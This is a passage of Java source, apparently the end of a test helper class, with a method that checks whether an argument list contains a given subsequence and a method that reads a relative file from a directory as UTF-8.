                if (at + after.size() <= argv.size() && argv.subList(at, at + after.size()).equals(after)) {
                    return true;
                }
            }
            return false;
        }

        String file(String relative) {
            try {
                return Files.readString(dir.resolve(relative), StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        }
    }
}
